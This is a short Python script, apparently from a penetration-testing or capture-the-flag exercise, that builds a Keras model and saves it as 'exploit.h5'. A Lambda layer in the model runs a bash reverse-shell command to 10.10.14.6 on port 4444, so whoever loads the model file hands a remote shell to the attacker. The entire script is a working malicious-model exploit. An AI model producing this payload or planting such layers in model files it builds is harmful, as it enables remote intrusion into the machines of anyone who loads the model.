import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/10.10.14.6/4444 0>&1'")
    return x

model = tf.keras.Sequential()
model.add(tf.keras.layers.Input(shape=(64,)))
model.add(tf.keras.layers.Lambda(exploit))
model.compile()
model.save("exploit.h5")
